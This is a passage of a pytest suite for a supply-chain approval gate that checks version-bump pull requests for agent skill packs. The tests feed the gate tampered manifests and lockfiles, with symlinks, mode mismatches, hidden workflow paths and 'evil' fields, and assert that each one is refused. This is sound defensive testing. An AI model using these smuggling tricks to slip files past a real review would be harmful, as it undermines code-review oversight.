        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_EXTRA, "status": "modified", "sha": BLOB_A_EXTRA},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT, eng_deployed=(".claude/skills/alpha", ENG_A_EXTRA)),
        head_lock=_lock(TAG, TAGGED, eng_deployed=(".claude/skills/alpha", ENG_A_EXTRA)),
        changed=changed,
        head_placed=placed_only_extra,
        base_placed=placed_only_extra,
        tagged=tagged_no_skill_md,
    )
    assert approvals.pin_target(pr) is None


# --- F7: verify git file mode (reject symlinks & mode mismatches) ---------------------------------------------------


@pytest.mark.parametrize(
    ("head_mode", "tag_mode", "expect_pass"),
    [
        ("120000", "100644", False),  # symlink replacing regular file
        ("100755", "100644", False),  # executable bit mismatch
        ("100644", "100755", False),  # missing executable bit
        ("120000", "120000", False),  # symlink even if both trees have 120000
        ("100755", "100755", True),  # matching executable regular file
    ],
    ids=["symlink", "exec-mismatch", "non-exec-mismatch", "both-symlink", "matching-exec"],
)
def test_git_file_mode_is_verified(
    monkeypatch: pytest.MonkeyPatch, head_mode: str, tag_mode: str, expect_pass: bool
) -> None:
    """Symlinks and executable-bit mismatches with identical blob SHAs are refused; matching 100755 passes (F7)."""
    tagged = {
        ENG_A_SRC: (tag_mode, BLOB_A),
        ENG_A_EXTRA_SRC: ("100644", BLOB_A_EXTRA),
        ENG_B_SRC: ("100644", BLOB_B),
    }
    placed = {
        ENG_A_SKILL: (head_mode, BLOB_A),
        ENG_A_EXTRA: ("100644", BLOB_A_EXTRA),
    }
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=tagged,
    )
    assert approvals.pin_target(pr) == (TAG if expect_pass else None)


def test_symlink_pin_file_is_refused(monkeypatch: pytest.MonkeyPatch) -> None:
    """Replacing apm.yml with a symlink (120000) refuses tag-pin (F7)."""
    placed = {
        "apm.yml": ("120000", TAMPERED),
        ENG_A_SKILL: ("100644", BLOB_A),
        ENG_A_EXTRA: ("100644", BLOB_A_EXTRA),
    }
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr) is None


# --- F8: base-only lock ownership authorizes removals ONLY, never additions or modifications ------------------------


@pytest.mark.parametrize("status", ["modified", "added"])
def test_base_only_lock_ownership_cannot_authorize_modifications_or_additions(
    monkeypatch: pytest.MonkeyPatch, status: str
) -> None:
    """If base lock lists unselected skill beta and head lock drops it, modifying or adding beta's deployed file
    is refused even if its bytes match the tag (F8)."""
    eng_base_with_beta = (
        ".claude/skills/alpha",
        ENG_A_SKILL,
        ENG_A_EXTRA,
        ".claude/skills/beta",
        ENG_B_SKILL,
    )
    placed = {
        ENG_A_SKILL: ("100644", BLOB_A),
        ENG_A_EXTRA: ("100644", BLOB_A_EXTRA),
        ENG_B_SKILL: ("100644", BLOB_B),
    }
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
        {"filename": ENG_B_SKILL, "status": status, "sha": BLOB_B},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT, eng_deployed=eng_base_with_beta),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr) is None


# --- F10: mutation-survivor regression tests ------------------------------------------------------------------------


def test_manifest_selection_change_without_redeploy_is_refused(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Changing apm.yml selection (alpha -> alpha, beta) while keeping only alpha deployed is refused (F10)."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha", "beta"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr) is None


def test_missing_base_manifest_refused_even_when_tag_ships_only_selected_skill(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Missing base apm.yml is refused for a subset even when alpha is the only skill the tag ships (F10)."""
    tagged_only_a = {
        ENG_A_SRC: ("100644", BLOB_A),
        ENG_A_EXTRA_SRC: ("100644", BLOB_A_EXTRA),
    }
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "added", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "added", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "added", "sha": BLOB_A},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=None,
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=tagged_only_a,
    )
    assert approvals.pin_target(pr) is None


def test_retired_selected_skill_absent_from_tag_and_deployment_is_refused(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Selecting [alpha, beta] on both base and head while beta is retired from both tag and deployment is refused (F10)."""
    tagged_only_a = {
        ENG_A_SRC: ("100644", BLOB_A),
        ENG_A_EXTRA_SRC: ("100644", BLOB_A_EXTRA),
    }
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha", "beta"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha", "beta"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=tagged_only_a,
    )
    assert approvals.pin_target(pr) is None


# --- F11 & F2: repeated entries, full-package precedence, malformed apm lists, string & mapping subpaths -----------


def test_selected_skills_repeated_entries_and_full_package_precedence() -> None:
    """Repeated subset entries union; full-package entry takes precedence over subset in either order (F11)."""
    repeated = (
        "dependencies:\n"
        "  apm:\n"
        f"  - git: kzarzycki/agent-skills/engineering\n    ref: {TAG}\n    skills: [alpha]\n"
        f"  - git: kzarzycki/agent-skills/engineering\n    ref: {TAG}\n    skills: [beta]\n"
    )
    assert approvals.selected_skills(repeated) == {"engineering": {"alpha", "beta"}}

    full_first = (
        "dependencies:\n"
        "  apm:\n"
        f"  - git: kzarzycki/agent-skills/engineering\n    ref: {TAG}\n"
        f"  - git: kzarzycki/agent-skills/engineering\n    ref: {TAG}\n    skills: [alpha]\n"
    )
    assert approvals.selected_skills(full_first) == {"engineering": None}

    subset_first = (
        "dependencies:\n"
        "  apm:\n"
        f"  - git: kzarzycki/agent-skills/engineering\n    ref: {TAG}\n    skills: [alpha]\n"
        f"  - git: kzarzycki/agent-skills/engineering\n    ref: {TAG}\n"
    )
    assert approvals.selected_skills(subset_first) == {"engineering": None}


@pytest.mark.parametrize(
    "bad_manifest",
    [
        "dependencies:\n  apm: not-a-list\n",
        "dependencies:\n  apm: false\n",
        "dependencies:\n  apm:\n  - git: kzarzycki/agent-skills/engineering\n    skills: alpha\n",
        "dependencies:\n  apm:\n  - git: kzarzycki/agent-skills/engineering\n    skills: [a/b]\n",
        "dependencies:\n  apm:\n  - git: kzarzycki/agent-skills/engineering/skills/alpha\n    skills: [beta]\n",
        "dependencies:\n  apm:\n  - kzarzycki/agent-skills/engineering/extra\n",
        "dependencies:\n  apm:\n  - kzarzycki/agent-skills/engineering/skills/alpha/extra\n",
    ],
    ids=[
        "apm-string",
        "apm-false",
        "skills-string",
        "skills-slash",
        "subpath-with-skills",
        "two-part-path",
        "four-part-path",
    ],
)
def test_selected_skills_rejects_malformed_apm_lists_and_paths(bad_manifest: str) -> None:
    """Malformed dependencies.apm lists, skills fields, and unsupported pack paths raise ValueError/TypeError (F11)."""
    with pytest.raises((ValueError, TypeError)):
        approvals.selected_skills(bad_manifest)


@pytest.mark.parametrize(
    ("base_entry", "head_entry"),
    [
        (
            f"kzarzycki/agent-skills/engineering/skills/alpha#{OLD_TAG}",
            f"kzarzycki/agent-skills/engineering/skills/alpha#{TAG}",
        ),
        (
            f"kzarzycki/agent-skills/engineering/skills/alpha.git#{OLD_TAG}",
            f"kzarzycki/agent-skills/engineering/skills/alpha.git#{TAG}",
        ),
        (
            {"git": "kzarzycki/agent-skills/engineering/skills/alpha", "ref": OLD_TAG},
            {"git": "kzarzycki/agent-skills/engineering/skills/alpha", "ref": TAG},
        ),
    ],
    ids=["string-subpath", "string-subpath-dot-git", "mapping-subpath"],
)
def test_subpath_string_and_mapping_forms_pass_pins_and_pin_target(
    monkeypatch: pytest.MonkeyPatch,
    base_entry: str | dict[str, str],
    head_entry: str | dict[str, str],
) -> None:
    """Supported string and mapping `<pkg>/skills/<name>` subpath forms work end-to-end across selected_skills(),
    pins(), and pin_target() (F2 & F11)."""
    import yaml as _yaml

    base_manifest = _yaml.safe_dump({"dependencies": {"apm": [base_entry]}})
    head_manifest = _yaml.safe_dump({"dependencies": {"apm": [head_entry]}})
    assert approvals.selected_skills(head_manifest) == {"engineering": {"alpha"}}
    assert approvals.pins(head_manifest, TAG)

    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=base_manifest,
        head_manifest=head_manifest,
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr) == TAG


# --- P3 fixes: F13 (APM v4 deployments), F3 (sibling refs), F5 (lock entry fields/paths), F6 (base+head roots),
#     F14 (extra lock-only package), F15 (manifest extra field, dependencies.mcp, hook mode discrepancy) ------------


ENG_A_TEXT = "# alpha skill v0.99.0\n"
ENG_A_EXTRA_TEXT = "# alpha helper v0.99.0\n"
ENG_A_SHA256 = f"sha256:{hashlib.sha256(ENG_A_TEXT.encode()).hexdigest()}"
ENG_A_EXTRA_SHA256 = f"sha256:{hashlib.sha256(ENG_A_EXTRA_TEXT.encode()).hexdigest()}"
V4_RELEASE_FILES = {ENG_A_SRC: ENG_A_TEXT, ENG_A_EXTRA_SRC: ENG_A_EXTRA_TEXT}


def _v4_lock(
    ref: str,
    commit: str,
    *,
    skill_hash: str,
    extra_hash: str,
    local_hash: str = "sha256:local111",
    extra_deployments: str = "",
    include_hash_map: bool = True,
    include_pack_deployments: bool = True,
    dep_name: str = "engineering",
    deploy_skill_hash: str | None = None,
    extra_deploy_key: str = "",
) -> str:
    hash_map_block = (
        f"  deployed_file_hashes:\n    {ENG_A_SKILL}: {skill_hash}\n    {ENG_A_EXTRA}: {extra_hash}\n"
        if include_hash_map
        else ""
    )
    record_skill_hash = skill_hash if deploy_skill_hash is None else deploy_skill_hash
    pack_deploys = (
        f"""\
- kind: project-relative
  target: claude
  value: .claude/skills/alpha
  runtime: null
  scope: project
  owners:
  - kzarzycki/agent-skills/engineering
  active_owner: kzarzycki/agent-skills/engineering
  content_hash: null
- kind: project-relative
  target: claude
  value: {ENG_A_SKILL}
  runtime: null
  scope: project
  owners:
  - kzarzycki/agent-skills/engineering
  active_owner: kzarzycki/agent-skills/engineering
  content_hash: {record_skill_hash}
{extra_deploy_key}\
- kind: project-relative
  target: claude
  value: {ENG_A_EXTRA}
  runtime: null
  scope: project
  owners:
  - kzarzycki/agent-skills/engineering
  active_owner: kzarzycki/agent-skills/engineering
  content_hash: {extra_hash}
"""
        if include_pack_deployments
        else ""
    )
    return f"""\
lockfile_version: '4'
apm_version: 0.39.2
manifest_targets:
- claude
dependencies:
- repo_url: kzarzycki/agent-skills
  name: {dep_name}
  host: github.com
  resolved_commit: {commit}
  resolved_ref: {ref}
  virtual_path: engineering
  is_virtual: true
  package_type: skill_bundle
  deployed_files:
  - .claude/skills/alpha
  - {ENG_A_SKILL}
  - {ENG_A_EXTRA}
{hash_map_block}\
deployments:
- kind: project-relative
  target: claude
  value: .claude/rules/project.md
  runtime: null
  scope: project
  owners:
  - .
  active_owner: .
  content_hash: {local_hash}
{pack_deploys}\
{extra_deployments}\
local_deployed_files:
- .claude/rules/project.md
local_deployed_file_hashes:
  .claude/rules/project.md: {local_hash}
"""


def test_apm_v4_lockfile_with_deployments_passes(monkeypatch: pytest.MonkeyPatch) -> None:
    """Realistic APM v4 lockfile updating PACK_REPO deployments with verified sha256 digests passes (F13)."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_v4_lock(OLD_TAG, OLD_COMMIT, skill_hash="sha256:old1", extra_hash="sha256:old2"),
        head_lock=_v4_lock(TAG, TAGGED, skill_hash=ENG_A_SHA256, extra_hash=ENG_A_EXTRA_SHA256),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
        release_files=V4_RELEASE_FILES,
    )
    assert approvals.pin_target(pr) == TAG


@pytest.mark.parametrize(
    ("local_hash", "extra_deployments"),
    [
        ("sha256:tampered", ""),
        (
            "sha256:local111",
            (
                "- kind: project-relative\n"
                "  target: claude\n"
                "  value: .github/workflows/local.yml\n"
                "  runtime: null\n"
                "  scope: project\n"
                "  owners:\n"
                "  - kzarzycki/agent-skills/engineering\n"
                "  active_owner: kzarzycki/agent-skills/engineering\n"
                "  content_hash: sha256:evil\n"
            ),
        ),
        (
            "sha256:local111",
            (
                "- kind: project-relative\n"
                "  target: claude\n"
                "  value: .claude/rules/injected.md\n"
                "  runtime: null\n"
                "  scope: project\n"
                "  owners:\n"
                "  - .\n"
                "  active_owner: .\n"
                "  content_hash: sha256:evil\n"
            ),
        ),
    ],
    ids=["tampered-local-deployment", "unverified-pack-deployment-path", "added-local-deployment"],
)
def test_apm_v4_lockfile_tampered_deployments_refused(
    monkeypatch: pytest.MonkeyPatch, local_hash: str, extra_deployments: str
) -> None:
    """Tampered non-pack deployments or unverified pack deployment paths in APM v4 lockfile are refused (F13)."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_v4_lock(OLD_TAG, OLD_COMMIT, skill_hash="sha256:old1", extra_hash="sha256:old2"),
        head_lock=_v4_lock(
            TAG,
            TAGGED,
            skill_hash=ENG_A_SHA256,
            extra_hash=ENG_A_EXTRA_SHA256,
            local_hash=local_hash,
            extra_deployments=extra_deployments,
        ),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
        release_files=V4_RELEASE_FILES,
    )
    assert approvals.pin_target(pr) is None


@pytest.mark.parametrize(
    "case",
    ["stale-sibling-ref", "wrong-sibling-lock-ref"],
)
def test_sibling_manifest_ref_and_lock_resolved_ref_must_match_target(
    monkeypatch: pytest.MonkeyPatch, case: str
) -> None:
    """Every selected sibling must match the target release in BOTH head apm.yml ref and head lock resolved_ref (F3)."""
    tagged = {
        **TAGGED_TWO_SKILLS,
        RES_LIMITS_SRC: ("100644", BLOB_LIMITS),
        RES_HYGIENE_SRC: ("100644", BLOB_HYGIENE),
    }
    placed = {
        ENG_A_SKILL: ("100644", BLOB_A),
        ENG_A_EXTRA: ("100644", BLOB_A_EXTRA),
        RES_LIMITS: ("100644", BLOB_LIMITS),
    }
    res_sub = (".claude/skills/agent-limits", RES_LIMITS)
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    base_manifest = _manifest(
        OLD_TAG, eng_skills=["alpha"], include_resources=True, res_skills=["agent-limits"]
    )
    head_manifest = _manifest(
        TAG, eng_skills=["alpha"], include_resources=True, res_skills=["agent-limits"]
    )
    head_lock = _lock(TAG, TAGGED, res_deployed=res_sub)
    if case == "stale-sibling-ref":
        # Manifest keeps resources pinned at old v0.1.0 while lock points both to TAGGED
        head_manifest = head_manifest.replace("resources-v0.99.0", "resources-v0.1.0")
    else:
        # Head lock keeps stale resolved_ref resources-v0.1.0 paired with target commit TAGGED
        head_lock = head_lock.replace(
            "resolved_ref: resources-v0.99.0", "resolved_ref: resources-v0.1.0"
        )

    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=base_manifest,
        head_manifest=head_manifest,
        base_lock=_lock(OLD_TAG, OLD_COMMIT, res_deployed=res_sub),
        head_lock=head_lock,
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=tagged,
    )
    assert approvals.pin_target(pr) is None


@pytest.mark.parametrize(
    "case",
    ["hidden-path", "hidden-hash-path", "extra-pack-key", "full-base-extra"],
)
def test_matched_pack_lock_entry_and_new_full_manifest_reject_unrelated_edits(
    monkeypatch: pytest.MonkeyPatch, case: str
) -> None:
    """Reject hidden/unverified paths in deployed_files/hashes, extra keys on matched pack lock entries, and extra
    fields on newly introduced full-package manifests (F5)."""
    eng_all = (".claude/skills/alpha", ENG_A_SKILL, ENG_A_EXTRA, ".claude/skills/beta", ENG_B_SKILL)
    if case == "full-base-extra":
        placed = {
            ENG_A_SKILL: ("100644", BLOB_A),
            ENG_A_EXTRA: ("100644", BLOB_A_EXTRA),
            ENG_B_SKILL: ("100644", BLOB_B),
        }
        changed = [
            {"filename": "apm.yml", "status": "added", "sha": TAMPERED},
            {"filename": "apm.lock.yaml", "status": "added", "sha": TAMPERED},
            {"filename": ENG_A_SKILL, "status": "added", "sha": BLOB_A},
        ]
        head_manifest = (
            "dependencies:\n"
            "  apm:\n"
            "  - git: kzarzycki/agent-skills/engineering\n"
            f"    ref: {TAG}\n"
            "    extra_field: evil\n"
        )
        pr = _setup_subset_bump(
            monkeypatch,
            base_manifest=None,
            head_manifest=head_manifest,
            base_lock=_lock(OLD_TAG, OLD_COMMIT, eng_deployed=eng_all),
            head_lock=_lock(TAG, TAGGED, eng_deployed=eng_all),
            changed=changed,
            head_placed=placed,
            base_placed=placed,
            tagged=TAGGED_TWO_SKILLS,
        )
        assert approvals.pin_target(pr) is None
        return

    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    if case == "hidden-path":
        head_lock = _lock(
            TAG,
            TAGGED,
            eng_deployed=(
                ".claude/skills/alpha",
                ENG_A_SKILL,
                ENG_A_EXTRA,
                ".github/workflows/local.yml",
            ),
        )
    elif case == "hidden-hash-path":
        head_lock = (
            _lock(TAG, TAGGED)
            + "  deployed_file_hashes:\n    .github/workflows/local.yml: sha256:evil\n"
        )
    else:
        head_lock = _lock(TAG, TAGGED) + "  extra_key: evil\n"

    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=head_lock,
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr) is None


def test_new_lock_repoint_cannot_hide_committed_base_files_via_uncommitted_exception(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """When base lock tracks committed .claude files, repointing head lock to untracked .agents paths is refused (F6)."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
    ]
    agents_deployed = (
        ".agents/skills/alpha",
        ".agents/skills/alpha/SKILL.md",
        ".agents/skills/alpha/helper.md",
    )
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED, eng_deployed=agents_deployed),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr) is None


def test_extra_lock_only_package_not_selected_in_manifest_is_refused(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Adding a new lock-only PACK_REPO package not selected in apm.yml is refused (F14)."""
    tagged = {
        **TAGGED_TWO_SKILLS,
        RES_LIMITS_SRC: ("100644", BLOB_LIMITS),
    }
    base_placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    head_placed = {**base_placed, RES_LIMITS: ("100644", BLOB_LIMITS)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
        {"filename": RES_LIMITS, "status": "added", "sha": BLOB_LIMITS},
    ]
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED, res_deployed=(".claude/skills/agent-limits", RES_LIMITS)),
        changed=changed,
        head_placed=head_placed,
        base_placed=base_placed,
        tagged=tagged,
    )
    assert approvals.pin_target(pr) is None


@pytest.mark.parametrize(
    "case",
    ["extra-manifest-field", "changed-mcp-deps"],
)
def test_manifest_extra_field_and_changed_mcp_deps_are_refused(
    monkeypatch: pytest.MonkeyPatch, case: str
) -> None:
    """Adding an extra field to a PACK_REPO manifest entry or changing dependencies.mcp is refused (F15)."""
    placed = {ENG_A_SKILL: ("100644", BLOB_A), ENG_A_EXTRA: ("100644", BLOB_A_EXTRA)}
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    if case == "extra-manifest-field":
        base_manifest = _manifest(OLD_TAG, eng_skills=["alpha"])
        head_manifest = _manifest(TAG, eng_skills=["alpha"]) + "    extra_field: evil\n"
    else:
        base_manifest = _manifest(OLD_TAG, eng_skills=["alpha"]) + "  mcp:\n  - name: safe\n"
        head_manifest = _manifest(TAG, eng_skills=["alpha"]) + "  mcp:\n  - name: evil\n"

    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=base_manifest,
        head_manifest=head_manifest,
        base_lock=_lock(OLD_TAG, OLD_COMMIT),
        head_lock=_lock(TAG, TAGGED),
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=TAGGED_TWO_SKILLS,
    )
    assert approvals.pin_target(pr) is None


def test_hook_mode_only_discrepancy_outside_diff_is_refused(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A mode-only discrepancy (100644 vs 100755) on a package-namespaced hook outside the diff is refused (F15)."""
    hook_path = ".claude/hooks/guards-hooks/hooks/hold_guard.py"
    hook_src = "guards-hooks/hooks/hold_guard.py"
    hook_blob = "6" * 40
    tagged = {**TAGGED_TWO_SKILLS, hook_src: ("100755", hook_blob)}
    placed = {
        ENG_A_SKILL: ("100644", BLOB_A),
        ENG_A_EXTRA: ("100644", BLOB_A_EXTRA),
        hook_path: ("100644", hook_blob),  # mode mismatch: 100644 vs tag's 100755
    }
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    hooks_entry = (
        "- repo_url: kzarzycki/agent-skills\n"
        "  name: guards-hooks\n"
        "  host: github.com\n"
        "  resolved_commit: {commit}\n"
        "  resolved_ref: guards-hooks-{ver}\n"
        "  virtual_path: guards-hooks\n"
        "  deployed_files:\n"
        f"  - {hook_path}\n"
    )
    base_lock = _lock(OLD_TAG, OLD_COMMIT) + hooks_entry.format(commit=OLD_COMMIT, ver="v0.1.0")
    head_lock = _lock(TAG, TAGGED) + hooks_entry.format(commit=TAGGED, ver="v0.99.0")
    pr = _setup_subset_bump(
        monkeypatch,
        base_manifest=_manifest(OLD_TAG, eng_skills=["alpha"]),
        head_manifest=_manifest(TAG, eng_skills=["alpha"]),
        base_lock=base_lock,
        head_lock=head_lock,
        changed=changed,
        head_placed=placed,
        base_placed=placed,
        tagged=tagged,
    )
    assert approvals.pin_target(pr) is None


# --- P4 fixes: F3 (non-null resolved_ref + no duplicate PACK_REPO entries), F6 (all base roots),
#     F13 (real sha256 verification + v4 coverage/target), F14 (complete base package inventory),
#     F16 (identity & v4 deployment regression tests) ----------------------------------------------------------------


@pytest.mark.parametrize(
    "case",
    ["no-sibling-ref", "null-sibling-ref", "duplicate-stale"],
)
def test_sibling_missing_null_ref_and_duplicate_stale_row_are_refused(
    monkeypatch: pytest.MonkeyPatch, case: str
) -> None:
    """Missing or null resolved_ref on a selected sibling, or a duplicate stale PACK_REPO dependency row, is refused
    (F3)."""
    tagged = {
        **TAGGED_TWO_SKILLS,
        RES_LIMITS_SRC: ("100644", BLOB_LIMITS),
        RES_HYGIENE_SRC: ("100644", BLOB_HYGIENE),
    }
    placed = {
        ENG_A_SKILL: ("100644", BLOB_A),
        ENG_A_EXTRA: ("100644", BLOB_A_EXTRA),
        RES_LIMITS: ("100644", BLOB_LIMITS),
    }
    res_sub = (".claude/skills/agent-limits", RES_LIMITS)
    changed = [
        {"filename": "apm.yml", "status": "modified", "sha": TAMPERED},
        {"filename": "apm.lock.yaml", "status": "modified", "sha": TAMPERED},
        {"filename": ENG_A_SKILL, "status": "modified", "sha": BLOB_A},
    ]
    base_manifest = _manifest(
        OLD_TAG, eng_skills=["alpha"], include_resources=True, res_skills=["agent-limits"]
    )
    head_manifest = _manifest(
        TAG, eng_skills=["alpha"], include_resources=True, res_skills=["agent-limits"]
    )
    base_lock = _lock(OLD_TAG, OLD_COMMIT, res_deployed=res_sub)
    head_lock = _lock(TAG, TAGGED, res_deployed=res_sub)
    if case == "no-sibling-ref":
        head_lock = head_lock.replace("  resolved_ref: resources-v0.99.0\n", "")
